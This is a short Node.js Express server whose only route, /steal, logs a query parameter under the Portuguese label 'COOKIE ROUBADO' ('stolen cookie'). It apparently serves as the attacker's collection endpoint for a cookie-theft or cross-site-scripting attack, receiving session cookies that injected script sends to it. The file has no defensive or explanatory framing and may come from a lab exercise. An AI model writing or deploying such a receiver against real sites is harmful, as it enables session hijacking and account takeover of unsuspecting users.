const express = require("express");

const app = express();

app.get("/steal", (req, res) => {

    console.log(
        "COOKIE ROUBADO:",
        req.query.c
    );

    res.send("ok");
});

app.listen(3000, () => {
    console.log("Listening on 3000");
});